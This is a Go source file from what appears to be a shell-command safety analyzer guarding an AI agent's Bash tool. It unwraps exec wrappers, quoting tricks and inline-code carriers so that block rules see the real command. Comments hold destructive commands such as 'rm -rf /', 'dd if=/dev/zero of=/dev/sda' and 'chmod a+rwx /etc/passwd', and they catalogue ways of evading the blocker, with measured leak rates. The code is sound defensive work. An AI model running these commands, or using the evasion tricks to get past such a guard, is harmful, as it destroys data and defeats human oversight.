			} else {
				flags[flag] = ""
			}
		} else if strings.HasPrefix(w, "-") && len(w) > 1 {
			for _, ch := range pathnorm.StripShellQuotes(w[1:]) {
				flags[string(ch)] = ""
			}
		} else {
			args = append(args, w)
		}
	}
	return flags, args
}

// ExecWrappers are commands that transparently execute another command passed
// as their trailing arguments. Like sudo, they must be "seen through" so that
// structural/semantic analysis matches the REAL executable. Otherwise an
// attacker bypasses every structural rule with a one-word prefix:
//
//	rm -rf /          → BLOCK
//	nice rm -rf /     → (Executable=="nice") dodges the rule
//
// Each of these either takes no positional args of its own (nohup, setsid) or
// only flags / KEY=VALUE assignments / numeric-or-duration positionals
// (env, nice, timeout, ionice, ...), all handled by isWrapperOption.
var ExecWrappers = map[string]bool{
	"sudo": true, "doas": true, // privilege wrappers (existing sudo behavior preserved)
	"env": true, "nohup": true, "setsid": true, "command": true, "exec": true,
	"nice": true, "ionice": true, "stdbuf": true, "timeout": true,
	"chrt": true, "taskset": true, "time": true,
	// The same GNU programs under the names Homebrew's coreutils gives them.
	// macOS has no `timeout` of its own, so there `gtimeout` is the usual name
	// (#5699). `genv` is not here: `env -S` is handled by name elsewhere.
	"gnohup": true, "gnice": true, "gstdbuf": true, "gtimeout": true,
	"eatmydata": true, "proxychains": true, "proxychains4": true, "catchsegv": true,
	// Tracers and sandboxes: all take flags (and flag values) before the
	// target command, so isWrapperOption already describes their operands.
	"strace": true, "ltrace": true, "unbuffer": true, "firejail": true,
	"torsocks": true, "torify": true, "systemd-run": true,
	// macOS: `caffeinate -i CMD` and `arch -x86_64 CMD` are the local
	// equivalents of nohup/setsid and are just as transparent.
	"caffeinate": true, "arch": true,
	// #3227. Every wrapper missing from this table leaked the SAME ~22% of the
	// BLOCKing corpus (against a 1.1% floor for wrappers already listed), so
	// membership — not per-wrapper rule coverage — is what decides whether a
	// command reaches a layer that can classify it. Two shapes were missing:
	//
	// Bare multiplexers and privilege/confinement switchers, which the
	// flag-only operand model already described correctly and which were simply
	// never listed. busybox and toybox matter most: in an Alpine or embedded
	// container `rm`, `wget` and `sh` ARE busybox applets, so `busybox rm -rf /`
	// is not evasion, it is how that image spells the command.
	"busybox": true, "toybox": true,
	"pkexec": true, "setpriv": true, "aa-exec": true,
	"valgrind": true, "linux32": true, "linux64": true,
	// Wrappers with a bare positional operand before the command. These needed
	// wrapperPositionalOperands to describe; flock's entry below used to say so.
	"flock": true, "chroot": true, "setarch": true,
	// runuser is BOTH a wrapper and a PrivilegeShellCarrier, and which one
	// applies is decided per invocation by carriesInlineCodeFlag: `-c 'CMD'`
	// stays with the carrier path (#3223), `-u USER -- CMD` unwraps here.
	"runuser": true,
	// #4597. zsh command-word spellings bash does not have. Claude Code's Bash
	// tool runs commands through the user's shell, which on a stock Mac is
	// /bin/zsh, so each of these runs the rest of the line as the command:
	//
	//   noglob, nocorrect, -   zshmisc(1) "PRECOMMAND MODIFIERS": "A simple
	//                          command may be preceded by a precommand
	//                          modifier, which will alter how the command is
	//                          interpreted." `-` prepends `-` to argv[0];
	//                          noglob turns off globbing; nocorrect turns
	//                          off spelling correction.
	//   repeat                 zshmisc(1) "COMPLEX COMMANDS", `repeat word do
	//                          list done`: "word is expanded and treated as
	//                          an arithmetic expression ... list is then
	//                          executed n times", with the short form
	//                          `repeat word sublist` under "ALTERNATE FORMS
	//                          FOR COMPLEX COMMANDS".
	//
	// Each was missing from this table and leaked the same 22.7% of the
	// BLOCKing corpus every absent wrapper leaks (587/2584, against 22 for
	// nohup). None takes options, and their operand counts are fixed, so
	// they are described by shellWordOperands rather than by the flag walk.
	// The EQUALS form `=cmd` (zshexpn(1) "`=' expansion") is a spelling of
	// the command word itself, not a wrapper; NormalizeExecName folds it.
	//
	// They are shell words, not programs: `/usr/local/bin/repeat` is somebody's
	// script, so isExecWrapper does not resolve a path to one of these. (The
	// #3991 program-name reading still reads that path as `repeat`, as it
	// reads every path command word by its name; it can only raise.)
	"noglob": true, "nocorrect": true, "-": true, "repeat": true,
	// Deliberately NOT wrappers:
	//   bwrap    — `--dev-bind SRC DST` takes TWO bare path operands after one
	//              flag. wrapperPositionalOperands counts operands per WRAPPER,
	//              not per flag, so it cannot express this; listing bwrap would
	//              mis-target a bind path as the command.
	//   xargs    — builds its command line from stdin; not a static prefix.
	//   gdb,     — value-taking options that are ambiguous or numerous enough
	//   perf,      that a wrong entry would re-target analysis onto an argument
	//   lldb,      (`gdb -ex CMD --args PROG`, `script -c CMD FILE`). Omission
	//   script     is the status quo; a wrong entry is a new miss. Same trade
	//              that keeps sudo's `-h` out of wrapperValueFlags.
	//   su       — the one privilege carrier still left out. Unlike runuser it
	//              has no spelling that runs a bare command word: `su USER` is
	//              an interactive login and `su USER -c 'CMD'` is inline code,
	//              already decomposed by PrivilegeShellCarriers (#3223). So a
	//              table entry would buy no detection and would need the
	//              positional-username form modelled to break nothing.
	//
	//              This entry, and runuser's, USED to say `su -c` was handled
	//              by ExtractInlineCode and that runuser could not be supported
	//              because "isWrapperOption cannot know that -u consumes the
	//              NEXT token". The first was false for four months (#3223); the
	//              second stopped being true when wrapperValueFlags landed
	//              (#3221) and nobody noticed, because a comment that explains
	//              an absence reads as a decision rather than a claim. If you
	//              are here to add a wrapper, re-verify the line telling you not
	//              to before believing it.
	//
	//   watch,   — carry shell source as a POSITIONAL argument rather than
	//   parallel   behind -c, so neither table fits: `watch -n1 'CMD'` and
	//              `parallel ::: 'CMD'` both run CMD through sh -c. Measured at
	//              34.3% each, the largest remaining carrier gap, and it needs
	//              the evalCode-style "an argument IS the source" shape rather
	//              than an entry here. Still open on #3227.
}

// isExecWrapper reports whether a command word names a transparent execution
// wrapper, resolving a path to the program it actually runs.
//
// The table is keyed on bare names and NormalizeExecName strips shell quoting
// but not the directory, so before #3057 `env` was recognized and
// `/usr/bin/env` was not — a one-token evasion of a defense that already knew
// the program, using the single most idiomatic way to invoke it (every shebang
// in existence writes it that way). `/bin/nice`, `/usr/bin/timeout` and the
// rest were the same. In the corpus sweep this cost 20.2% of BLOCKing commands
// versus 11.1% for the bare-name form.
//
// Only absolute and home-anchored paths are resolved. A relative `./env` is far
// more likely to be a project script that happens to share the name than the
// system tool, and treating it as a wrapper would shift analysis onto its
// argument.
func isExecWrapper(word string) bool {
	name := NormalizeExecName(word)
	if ExecWrappers[name] {
		return true
	}
	if strings.HasPrefix(name, "/") || strings.HasPrefix(name, "~/") {
		base := path.Base(name)
		return ExecWrappers[base] && !isShellWord(base)
	}
	return false
}

var wrapperAssignRe = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*=`)

// numeric, decimal, duration (5, 5s, 0.5, 1m), or hex mask (0x3) — the only
// positional argument shapes the wrappers accept before their target command.
// A real command name never matches these, so skipping them can never swallow
// the executable.
var wrapperNumArgRe = regexp.MustCompile(`^(0x[0-9a-fA-F]+|[0-9]+(\.[0-9]+)?[smhd]?)$`)

// NormalizeExecName strips the shell quoting/escaping that the shell collapses
// before resolving a command name, so obfuscated executables match their real
// name: "\rm", "\"rm\"", "'rm'", "r\"\"m", "rm”", "r\m" all → "rm".
//
// This defeats a standard alias-evasion / detection-evasion trick: `\rm`,
// `"rm"`, and friends all execute rm in a real shell, but a naive parser keeps
// the quotes/backslash in the token and the executable no longer equals "rm".
//
// Scoped to the executable position only: real command names never contain
// quote or backslash characters, so removing them here is safe. Args keep their
// original form (quotes/backslashes can be meaningful in arguments). Words that
// carry a dynamic expansion ($VAR, $(...), backticks) are returned unchanged —
// their runtime value can't be resolved statically.
//
// It also folds zsh's EQUALS form, `=name` → `name` (#4597; see
// equalsCommandName).
func NormalizeExecName(s string) string {
	if name, ok := equalsCommandName(s); ok {
		return name
	}
	// Same shell quote/escape stripping as protected-path and argument-glob
	// matching — kept in pathnorm so all three surfaces collapse quotes
	// identically (issue #2813).
	return pathnorm.StripShellQuotes(s)
}

// equalsNameStop are the characters that keep a word after `=` from being a
// static command name: whitespace, an expansion, a glob, a quote left over, or
// shell syntax.
const equalsNameStop = " \t\n\r=$`'\"\\*?[]{}()<>|&;!~#"

// equalsCommandName reads zsh's EQUALS expansion of a command word (#4597).
//
// zshexpn(1), "`=' expansion": "If a word begins with an unquoted `=' and the
// EQUALS option is set, the remainder of the word is taken as the name of a
// command. If a command exists by that name, the word is replaced by the full
// pathname of the command." EQUALS is on by default, so on a stock Mac
// `=chmod a+rwx /etc/passwd` runs /bin/chmod while every layer here saw an
// executable named "=chmod". In bash the same word is "command not found", so
// folding it can only make a command that runs visible; it cannot change one.
//
// Only when the remainder is a static word: a plain name (`=rm`), quoted
// pieces of one (`=r'm'`, which zsh also resolves), or a path (`=/bin/rm`).
// `=` alone (zsh: command not found), a quoted `'='rm` (not an expansion), an
// expansion (`=$x`, whose value is not known here) and zsh's `=(cmd)` process
// substitution are left as written, i.e. as they were before. (A caller that
// dequotes the word before calling this folds `'='rm` too. zsh would not run
// that word, so the only cost is reading a command that fails as the one it
// names.)
func equalsCommandName(s string) (string, bool) {
	if len(s) < 2 || s[0] != '=' {
		return "", false
	}
	name := pathnorm.StripShellQuotes(s[1:])
	if name == "" || strings.ContainsAny(name, equalsNameStop) {
		return "", false
	}
	return name, true
}

// isWrapperOption reports whether tok is an option/operand consumed by an exec
// wrapper (and therefore not the wrapped command itself).
func isWrapperOption(tok string) bool {
	if tok == "" {
		return false
	}
	if strings.HasPrefix(tok, "-") {
		return true
	}
	if wrapperAssignRe.MatchString(tok) {
		return true
	}
	return wrapperNumArgRe.MatchString(tok)
}

// StripExecWrappers peels off leading execution-wrapper commands (sudo, env,
// nice, timeout, ...) and their options, returning the words starting at the
// real target command. Handles nesting ("sudo nice rm", "nohup setsid rm").
// If a wrapper has no trailing command (e.g. bare "env", "env -i", "sudo -i"),
// the wrapper is left in place so it is still represented as the executable.
func StripExecWrappers(words []string) []string {
	out, _, _ := stripExecWrappers(words)
	return out
}

// stripExecWrappers is StripExecWrappers that also returns the first zsh
// command-word construct (a shellWordOperands key) it peeled, or "" (#4597),
// for CommandSegment.ZshShellWord, and, for CommandSegment.ZshOperandWords,
// every word consumed from the first zsh construct or EQUALS word onward:
// main read those as arguments of an unknown executable. Operands consumed
// by wrappers BEFORE that point are not returned: main dropped them too, and
// returning them would raise decisions outside #4597.
func stripExecWrappers(words []string) ([]string, string, []string) {
	shellWord := ""
	var consumed []string
	retain := false
	// Need at least the wrapper plus one more token to unwrap.
	for len(words) > 1 {
		if !isExecWrapper(words[0]) {
			break
		}
		target := wrapperTargetIndex(words)
		if target >= len(words) {
			break // wrapper with no real target — keep it as the executable
		}
		name := NormalizeExecName(words[0])
		if isShellWord(name) && shellWord == "" {
			shellWord = name
		}
		// Main stopped unwrapping at the first zsh construct or EQUALS word:
		// neither was a wrapper there, so main scanned every word after it,
		// including the operands of wrappers further in. From that point on,
		// keep what each wrapper consumes (Codex pass 2 on #4627, Gary
		// 2026-10-28).
		if isShellWord(name) || strings.HasPrefix(words[0], "=") {
			retain = true
		}
		if retain {
			consumed = append(consumed, words[1:target]...)
		}
		words = words[target:]
	}
	return words, shellWord, consumed
}

// StripExecWrapperPrefix returns the command text starting at the real target
// of any leading execution wrappers, or "" when there is no wrapper to peel.
//
//	"env dd if=/dev/zero of=/dev/sda"  ->  "dd if=/dev/zero of=/dev/sda"
//	"/usr/bin/env rm -rf /"            ->  "rm -rf /"
//	"sudo nice -n 19 rm -rf /"         ->  "rm -rf /"     (nesting)
//	"LC_ALL=C sudo dd if=/dev/zero"    ->  "dd if=/dev/zero"
//	"rm -rf /"                         ->  ""             (nothing to do)
//
// This is the regex layer's half of #3057. StripExecWrappers already gives the
// structural/semantic/dataflow analyzers a wrapper-transparent view, but the
// regex layer matches raw text and had no equivalent, which left a hard 11.1%
// floor: `^(sudo\s+)?dd\s+.*if=/dev/(zero|urandom)` is defeated by
// `env dd if=/dev/zero of=/dev/sda` no matter how well the AST layers see it.
//
// An exec wrapper is the same shape of prefix that #3048 handled for env
// assignments and `!` — it does not change WHICH command runs — so the caller
// matches this form IN ADDITION to the original text, never instead of it.
// Rules that deliberately key on the wrapper itself (the pkexec/doas/runuser
// privilege-escalation rules, `strace -p PID`) still see the raw command.
//
// Because it anchors at CallExpr.Args[0], which the parser places after any
// leading assignments and `!`, it composes with StripCommandPrefixes for free:
// the assignment case falls out without a second pass.
func StripExecWrapperPrefix(command string) string {
	file, err := ParseText(command, syntax.KeepComments(false), syntax.Variant(syntax.LangBash))
	if err != nil || len(file.Stmts) != 1 {
		return ""
	}

	call := leftmostCallExpr(file.Stmts[0])
	if call == nil || len(call.Args) == 0 {
		return "" // an assignment-only statement has no command word
	}

	target, words := execWrapperTarget(call)
	// zsh's EQUALS form on the target (`=rm -rf /`, `noglob =rm -rf /`) is
	// sliced past its `=` so the anchored form names the command (#4597).
	// That alone is something to strip, even with no wrapper in front.
	skip := 0
	if _, ok := equalsCommandName(words[target]); ok {
		skip = 1
	}
	if target == 0 && skip == 0 {
		return ""
	}

	start := int(call.Args[target].Pos().Offset()) + skip
	if start < 0 || start > len(command) || (start == 0 && skip == 0) {
		return ""
	}
	stripped := strings.TrimSpace(command[start:])
	if stripped == "" || stripped == command {
		return ""
	}
	return stripped
}

// execWrapperTarget returns the index into call.Args of the command that any
// leading execution wrappers run (0 when Args[0] is not a wrapper, or is one
// with no target), along with every argument as written.
//
// It walks wrappers the same way StripExecWrappers walks words, but tracking
// the AST index so a caller can address the ORIGINAL text (quoting, spacing)
// rather than a reconstruction. Both walks share isExecWrapper and
// wrapperTargetIndex so the regex layer's view of a wrapper's operands can
// never drift from the AST layer's — the drift #3221 was measuring in the
// first place. StripExecWrapperPrefix slices the command from here; the
// emitted-escape reading (#4604) finds a wrapped printf/echo from here.
func execWrapperTarget(call *syntax.CallExpr) (int, []string) {
	target, words, _ := execWrapperHops(call)
	return target, words
}

// execWrapperHops is execWrapperTarget that also returns the index of every
// wrapper it peeled, in order, so a caller can ask what each one runs.
func execWrapperHops(call *syntax.CallExpr) (int, []string, []int) {
	words := make([]string, len(call.Args))
	for i, a := range call.Args {
		words[i] = WordToString(a)
	}
	target := 0
	var hops []int
	for target < len(call.Args)-1 {
		if !isExecWrapper(words[target]) {
			break
		}
		next := target + wrapperTargetIndex(words[target:])
		if next >= len(call.Args) {
			break // wrapper with no real target — leave it as the executable
		}
		hops = append(hops, target)
		target = next
	}
	return target, words, hops
}

// CarriesShellSource reports whether seg delivers SHELL source to a shell, and
// is therefore worth decomposing and re-analysing with shell rules.
//
// This predicate used to be written out twice — once as the sub-parse gate in
// walkStmt, once inverted as the skip condition in InlineCodeFragments — and
// each new carrier class had to be added to both. #3223 measured what happens
// when only some surfaces learn about a carrier: teaching ExtractInlineCode
// about `su -c` alone left the payload undecomposed for structural and semantic
// rules and measured 12.6% against a 2.4% control, i.e. it read like a fix that
// had not worked. Collapsing the two copies into this one function means a new
// entry cannot reach one surface and miss the other.
//
// CodeInterpreters are deliberately NOT here even though ExtractInlineCode
// handles them: a `python3 -c` payload is Python, and matching shell rules
// against it re-creates the inert string-literal false positives of #1570/#2995.
func CarriesShellSource(seg CommandSegment) bool {
	return seg.IsShell ||
		seg.Executable == "eval" || seg.Executable == "trap" ||
		seg.ProcSubstLiteral != "" ||
		PrivilegeShellCarriers[seg.Executable] ||
		seg.SourceArg != ""
}

// ExtractInlineCode extracts the code argument from interpreters that accept
// inline code: bash -c 'code', python -c 'code', eval 'code', etc.
func ExtractInlineCode(seg CommandSegment) string {
	// eval is the most direct inline-code carrier there is: unlike an
	// interpreter, it takes no options, so every argument IS the source (#3059).
	if seg.Executable == "eval" {
		return evalCode(seg.Args)
	}
	if seg.Executable == "trap" {
		return trapCode(seg.Args)
	}
	// "source"/"." are shell builtins, not interpreter binaries — IsShell is
	// false for both — so this must be checked before the IsShell/
	// CodeInterpreters gate below or it would never be reached (#3190).
	if seg.ProcSubstLiteral != "" {
		return seg.ProcSubstLiteral
	}
	// `su -c 'CMD'` and `runuser -u USER -c 'CMD'` hand CMD to a shell exactly
	// the way `bash -c` does. Checked before the gate below for the same reason
	// source/. is: neither is IsShell nor a CodeInterpreter, so both would fall
	// through with the payload already parsed and sitting in CFlagArg (#3223).
	//
	// Only the -c shape. `su USER <<EOF` also feeds shell source over stdin, but
	// #3081 is the standing warning that two delivery mechanisms which look like
	// one bug class can behave nothing alike -- here-string leaked 0.1% where
	// heredoc leaked 26.4%. That form needs its own measurement, not an
	// assumption inherited from this one.
	if PrivilegeShellCarriers[seg.Executable] {
		if seg.CFlagArg != "" {
			return payloadValue(seg.CFlagArg)
		}
		return ""
	}
	// A shell-source carrier's flag value / trailing operand (#3232). Checked
	// before the IsShell/CodeInterpreters gate below for the same reason
	// source/. and the privilege carriers are: none of `man`, `flock`, `tar`,
	// `sort`, `watch` is a shell or an interpreter, so all of them would fall
	// through with the payload already captured and sitting unused in SourceArg.
	if seg.SourceArg != "" {
		return payloadValue(seg.SourceArg)
	}
	if !seg.IsShell && !CodeInterpreters[seg.Executable] {
		return ""
	}
	// CFlagArg is the positionally-captured payload (see its doc comment) —
	// preferred because it survives a value-taking flag before "-c"
	// ("bash -O expand_aliases -c 'code'") that shifts Args[0] away from the
	// real payload (#3059). Falls back to the Flags/Args pair for shapes
	// CFlagArg wasn't populated for (there is none left, but the fallback is
	// harmless and keeps this defensive against future callers).
	if seg.CFlagArg != "" {
		return payloadValue(seg.CFlagArg)
	}
	if _, hasC := seg.Flags["c"]; hasC {
		if len(seg.Args) > 0 {
			return payloadValue(seg.Args[0])
		}
	}
	// A heredoc body is shell source read via stdin instead of argv — the same
	// execution shape as -c, just a different delivery mechanism (#3081). Only
	// reached for seg.IsShell (HeredocBody is never populated for a
	// CodeInterpreters entry — see the InInterpreterHeredoc doc comment in
	// intent.go for why a non-shell interpreter's heredoc body must NOT be
	// treated as shell source).
	if seg.HeredocBody != "" {
		return seg.HeredocBody
	}
	// A here-string body is shell source read via stdin instead of argv — the
	// same execution shape as the heredoc case just above, just spelled with
	// `<<<` instead of `<<`/`<<-` (#3242). Only reached for seg.IsShell for
	// the same reason HeredocBody is.
	if seg.HereStringBody != "" {
		return seg.HereStringBody
	}
	return ""
}

// evalCode reconstructs the shell source `eval` would run. Bash's eval takes
// no options: every argument is literal shell source, individually dequoted
// (each argv entry is already one complete shell word) and rejoined with a
// single space, mirroring what eval itself does with its argv before
// re-parsing the result (#3059) — `eval 'rm' '-rf' '/'` and
// `eval 'rm -rf /'` and `eval rm -rf /` all reconstruct to "rm -rf /".
func evalCode(args []string) string {
	if len(args) == 0 {
		return ""
	}
	parts := make([]string, len(args))
	for i, a := range args {
		parts[i] = payloadValue(a)
	}
	return strings.Join(parts, " ")
}

// trapCode extracts the action argument from a `trap` invocation, the same
// deferred-execution shape as eval/-c/heredoc: the action string is shell
// source that runs later, outside the statement that defines it (on EXIT,
// ERR, DEBUG, RETURN, or a caught signal) — a natural place to smuggle a
// destructive command past reviewers who read the visible command stream and
// see only "trap ... EXIT" (#3084).
//
// Bash's syntax is `trap [-lp] [[arg] sigspec ...]`. arg is only the ACTION
// when at least one sigspec follows it — a single remaining word alone is a
// sigspec being reset to default (`trap INT`), not code, and `-l`/`-p` never
// carry an action (both land in seg.Flags, never seg.Args, so they don't
// affect this count). Requiring 2+ args keeps `trap -p` and `trap -l` from
// being misread as code. A bare `-` action (`trap - DEBUG`) is bash's reset
// placeholder, not code, so it is excluded too.
func trapCode(args []string) string {
	if len(args) < 2 {
		return ""
	}
	action := payloadValue(args[0])
	if action == "-" {
		return ""
	}
	return action
}

// InlineCodeFragments returns the code carried inside every `-c` interpreter
// invocation in a command, dequoted and ready to be matched or re-parsed.
//
//	"bash -c 'dd if=/dev/zero of=/dev/sda'"  ->  ["dd if=/dev/zero of=/dev/sda"]
//	"rm -rf /"                               ->  nil
//
// Fixing the parse (see unwrapOuterQuotes) lets the STRUCTURAL analyzer see
// inside `bash -c '...'`, but the regex layer still matches against text whose
// anchors see `bash -c ...`, so rules like `^(sudo\s+)?dd\s+.*if=/dev/(zero|…)`
// keep missing. Exposing the fragments lets the regex analyzer match them as
// additional candidates (#3050).
//
// SHELL sources only — deliberately NOT python/node/ruby, even though
// ExtractInlineCode handles those too. A `python3 -c` payload is Python source,
// not a shell command, so matching shell rules against it re-creates the inert
// string-literal false positives fixed in #1570, #1788 and #2995: a Python
// string that merely MENTIONS `~/.ssh/id_rsa` or `>> $GITHUB_PATH` is text
// being processed, not an access being performed. Analysing interpreter source
// needs the language-aware path, not shell regexes. eval's and trap's argument
// IS shell source (not a separate interpreter), so both belong on this side of
// the line too (#3059, #3084). A literal echo/printf process substitution fed
// to source/./a shell interpreter is shell source too — ProcSubstLiteral is
// only ever populated for that shell-only shape (#3190).
func InlineCodeFragments(command string) []string {
	parsed := Parse(command, 2)
	if parsed == nil {
		return nil
	}
	var out []string
	for _, seg := range parsed.Segments {
		if !CarriesShellSource(seg) {
			continue
		}
		if code := ExtractInlineCode(seg); code != "" {
			out = append(out, code)
		}
	}
	return out
}

// unwrapOuterQuotes removes ONE matched pair of surrounding quotes.
//
// Segment args come from WordToString, which prints via the syntax printer and
// therefore preserves quoting. Handing that text straight back to the parser
// re-parses `'rm -rf /'` as a single quoted word — one executable literally
// named "rm -rf /" — so every structural/semantic check keyed on
// Executable == "rm" missed, and `bash -c 'rm -rf /'` degraded from BLOCK to
// AUDIT while the bare command BLOCKed (issue #3050; 32% of BLOCKing commands
// leaked this way).
//
// Inner quoting is left untouched, so `bash -c 'echo "hi"'` still re-parses as
// `echo "hi"` rather than being flattened. Also handles the $'...' ANSI-C form.
//
// This is the FALLBACK now, not the primary path — payloadValue calls it only
// for a word it cannot resolve statically (#3241). It is kept rather than
// inlined because that residue is real: a payload carrying a ParamExp or a
// CmdSubst has no statically-knowable value, and stripping its outer quotes is
// still the right approximation.
//
// One correction to what this comment used to claim: it said only a MATCHED
// outer pair is removed. First-char/last-char equality is not matching, and on
// `'rm'\ '-rf'\ '/'` it takes one quote from each of two DIFFERENT spans and
// emits the corrupted `rm'\ '-rf'\ '/`. That shape now resolves through
// payloadValue instead, so the wrong answer here is no longer reachable for it
// — but do not read this function as doing more than it does.
func unwrapOuterQuotes(s string) string {
	if strings.HasPrefix(s, "$'") && strings.HasSuffix(s, "'") && len(s) >= 3 {
		return s[2 : len(s)-1]
	}
	if len(s) >= 2 {
		if q := s[0]; (q == '\'' || q == '"') && s[len(s)-1] == q {
			return s[1 : len(s)-1]
		}
	}
	return s
}

// HasFlag checks if a flag key exists in the flags map.
func HasFlag(flags map[string]string, key string) bool {
	_, ok := flags[key]
	return ok
}

// ---------------------------------------------------------------------------
// Predicate helpers
// ---------------------------------------------------------------------------

var ShellInterpreters = map[string]bool{
	"sh": true, "bash": true, "zsh": true, "dash": true,
	"ksh": true, "fish": true, "csh": true, "tcsh": true,
	// Spellings that execute stdin exactly as their siblings do. Omitting
	// them let `| mksh`, `| ash`, `| rbash`, `| ksh93` launder a piped
	// command past the inertness-label withdrawal (#3796 review). ksh93 is
	// literally /bin/ksh on macOS.
	"ksh93": true, "mksh": true, "ash": true, "rbash": true,
}

var CodeInterpreters = map[string]bool{
	"python": true, "python3": true, "python2": true,
	"node": true, "ruby": true, "perl": true, "lua": true,
	"php": true,
	// Reconciles this map with the classifier's own interpHered regex
	// (internal/analyzer/intent.go), which already GRANTS
	// in_interpreter_heredoc for Rscript and osascript. One list granting a
	// label the other cannot revoke is how `| osascript` kept an inertness
	// excuse while executing its stdin (#3796 review; osascript and tclsh
	// verified to run stdin as a program).
	"tclsh": true, "osascript": true, "Rscript": true,
}

// PrivilegeShellCarriers are privilege-switching programs whose `-c` argument
// is shell source, run by the target user's shell (issue #3223).
//
// They are neither shell binaries (IsShell) nor code interpreters
// (CodeInterpreters), which is precisely why they were missed. The ExecWrappers
// table excludes `su` on the grounds that `su -c 'CMD'` "carries inline code, a
// different shape (see ExtractInlineCode / InlineCodeFragments)" -- and
// ExtractInlineCode did not handle it either. The comment described a division
// of labour that neither side implemented, so `su -c 'rm -rf /'` reached no
// layer that could decompose it. Documented is not enforced.
//
// The parser was already doing the hard part: parseSegment captures the -c
// payload into CFlagArg for every spelling -- `su -c 'CMD'`, `su root -c 'CMD'`,
// `su - root -c 'CMD'`, `su -l root -c 'CMD'`, `runuser -u root -c 'CMD'` --
// so a single gate was discarding a fully-parsed payload.
var PrivilegeShellCarriers = map[string]bool{
	"su": true, "runuser": true,
}

// IsShellInterpreter reports whether exe names a shell: a ShellInterpreters
// entry, that name with a version suffix, or the restricted spelling of a
// shell that defines one (#4386).
//
// Spellings are matched by shape rather than listed one at a time, because
// the list kept missing them: `| sudo zsh5`, `| env zsh5`, `| rzsh` and
// `| rksh93` after a download decided AUDIT while `| sudo bash` BLOCKed. Two
// shapes, each a name that runs its stdin exactly as its base shell does:
//
//   - a version suffix: digits and dots ending in a digit, optionally after
//     one dash — zsh5 (Debian ships /bin/zsh5), ksh93, bash5.2, and
//     zsh-5.9 (zsh's own install links it beside zsh);
//   - a restricted name: rbash (bash(1) RESTRICTED SHELL), rzsh (zsh(1):
//     restricted when the basename starts with r), rksh (ksh(1): rksh,
//     rksh93). A restricted shell still runs every command it reads.
//
// Deliberately NOT a shell: rsh. ksh93 does treat an argv[0] of rsh as
// restricted, but on macOS and Linux the binary named rsh is the BSD
// remote-shell client, and reading `rsh host cmd` as shell source would be a
// guess. A dash, sh or tcsh with an r in front is no shell anyone installs.
//
// Direction, classified per call site when this widened: every caller uses a
// match to analyse MORE (capture -c/heredoc bodies as shell source, treat a
// pipe sink as an executor and withdraw an inertness exemption, attribute a
// receipt conservatively), never to excuse a finding. Two lists that use a
// match to SKIP text are kept literal on purpose: normalize's
// nestedShellInterpreters and argclass's commandRegistry mark everything after
// `<shell> -c` as inert for path extraction, so widening them would lower
// protected-path decisions. The substitution scope model reads the
// ShellInterpreters map directly and is frozen (#3769).
func IsShellInterpreter(exe string) bool {
	if ShellInterpreters[exe] || restrictedShellNames[exe] {
		return true
	}
	base := stripShellVersion(exe)
	return base != "" && (ShellInterpreters[base] || restrictedShellNames[base])
}

// restrictedShellNames are the restricted spellings of a ShellInterpreters
// entry that its own manual defines (rbash is a ShellInterpreters entry
// already). Closed: each one is the documented argv[0] of a shell.
var restrictedShellNames = map[string]bool{
	"rzsh": true, // zsh(1) RESTRICTED SHELL
	"rksh": true, // ksh(1): rksh, rksh93
}

// stripShellVersion returns exe without a trailing version suffix — digits and
// dots ending in a digit, optionally after one dash — or "" when exe has no
// such suffix or nothing before it.
func stripShellVersion(exe string) string {
	i := len(exe)
	for i > 0 && (exe[i-1] >= '0' && exe[i-1] <= '9' || exe[i-1] == '.') {
		i--
	}
	suffix := exe[i:]
	if suffix == "" || suffix[0] == '.' || suffix[len(suffix)-1] == '.' || strings.Contains(suffix, "..") {
		return ""
	}
	if i > 0 && exe[i-1] == '-' {
		i--
	}
	return exe[:i]
}

func IsShellOrInterpreter(exe string) bool {
	return IsShellInterpreter(exe) || CodeInterpreters[exe]
}

func IsDownloadCommand(exe string) bool {
	switch exe {
	case "curl", "wget", "fetch", "aria2c":
		return true
	}
	return false
}

func IsDangerousPipeTarget(exe string) bool {
	switch exe {
	case "crontab", "at", "tee", "dd", "mysql", "psql", "sqlite3":
		return true
	}
	return false
}

func IsSubcommandTool(exe string) bool {
	switch exe {
	case "npm", "pip", "pip2", "pip3", "yarn", "pnpm", "cargo", "go",
		"git", "docker", "kubectl", "brew", "apt", "apt-get",
		"systemctl", "service", "gh",
		"terraform", "tofu", "terragrunt", "pulumi", "cdk", "helm",
		// macOS `security`: the verb is the command (find-generic-password
		// prints a Keychain item, delete-generic-password removes one), and
		// several verbs share option letters (-w prints for find and sets for
		// add), so a structural rule needs the verb to say which it means.
		"security":
		return true
	}
	return false
}

// ---------------------------------------------------------------------------
// Internal helpers
// ---------------------------------------------------------------------------

func redirectOpString(redir *syntax.Redirect) string {
	switch redir.Op {
	case syntax.RdrOut:
		return ">"
	case syntax.AppOut:
		return ">>"
	case syntax.RdrIn:
		return "<"
	default:
		return redir.Op.String()
	}
}

// redirectFd returns the descriptor written before redir's operator ("2" in
// `2> f`), or "" when none is written. See Redirect.Fd.
func redirectFd(redir *syntax.Redirect) string {
	if redir.N == nil {
		return ""
	}
	return redir.N.Value
}

func binaryOpString(op syntax.BinCmdOperator) string {
	switch op {
	case syntax.Pipe, syntax.PipeAll:
		// "|&" is "2>&1 |": the right side still reads the left side's output
		// (#4380), so every "|" predicate must see it.
		return "|"
	case syntax.AndStmt:
		return "&&"
	case syntax.OrStmt:
		return "||"
	default:
		return op.String()
	}
}
